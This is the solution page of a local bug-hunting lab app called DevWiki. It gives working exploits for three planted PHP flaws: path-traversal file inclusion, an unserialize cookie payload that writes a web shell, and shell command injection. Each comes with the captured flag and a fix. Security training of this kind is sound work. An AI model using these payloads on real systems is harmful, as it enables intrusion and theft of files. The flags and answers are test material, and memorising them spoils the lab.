# DevWiki — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution devwiki`.

Start with `bountylab start devwiki` and open `http://127.0.0.1:18089`.
No login is needed.

---

## 1. `lfi-pages` (high, CWE-98, 350 points)

**Root cause:** `include __DIR__ . '/pages/' . $page;` with no confinement.

```powershell
curl.exe -s "http://127.0.0.1:18089/?page=../../secret/flag1.txt"
```

The included text file is printed:

```
FLAG{lfi_1nclud3s_0uts1d3_th3_p4g3s_d1r}
```

**Fix:** allow-list page names (`in_array($page, ['home.php', 'notes.php', 'about.php'], true)`),
never include user paths.

---

## 2. `php-object-injection` (critical, CWE-502, 500 points)

**Root cause:** the `prefs` cookie is `unserialize(base64_decode(...))`,
and `TemplateCache::__destruct()` writes `$data` to `$file`.

1. Build the payload (any PHP or your own serializer):

```php
$o = new TemplateCache();
$o->file = '/var/www/html/shell.php';
$o->data = '<?php echo file_get_contents("/var/www/secret/flag2.txt"); ?>';
echo base64_encode(serialize($o));
```

The resulting cookie is (lengths must match exactly):

```
TzoxMzoiVGVtcGxhdGVDYWNoZSI6Mjp7czo0OiJmaWxlIjtzOjIzOiIvdmFyL3d3dy9odG1sL3NoZWxsLnBocCI7czo0OiJkYXRhIjtzOjYxOiI8P3BocCBlY2hvIGZpbGVfZ2V0X2NvbnRlbnRzKCcvdmFyL3d3dy9zZWNyZXQvZmxhZzIudHh0Jyk7ID8+Ijt9
```

(serialized: `O:13:"TemplateCache":2:{s:4:"file";s:23:"/var/www/html/shell.php";s:4:"data";s:61:"<?php echo file_get_contents('/var/www/secret/flag2.txt'); ?>";}`)

2. Send it, then call the shell:

```powershell
curl.exe -s -b "prefs=<the base64 above>" http://127.0.0.1:18089/
curl.exe -s http://127.0.0.1:18089/shell.php
```

```
FLAG{php_0bj3ct_1nj3ct10n_t0_w3bsh3ll}
```

**Fix:** never unserialize untrusted data (`json_decode` instead), and don't
give destructors file-write power.

---

## 3. `shell-command-injection` (critical, CWE-78, 450 points)

**Root cause:** `shell_exec('grep -rin "' . $query . '" ' . __DIR__ . '/notes 2>&1')`.

```powershell
curl.exe -s "http://127.0.0.1:18089/?q=x%22%20/dev/null%3B%20cat%20/var/www/secret/flag3.txt%20%23"
```

(decoded: `x" /dev/null; cat /var/www/secret/flag3.txt #`)

```
FLAG{c0mm4nd_1nj3ct10n_1n_th3_s34rch}
```

**Fix:** use `escapeshellarg($query)` or, better, avoid the shell entirely
(grep in PHP / a proper search index).

---

## Flags

Submit each with `bountylab submit devwiki <flag>`.
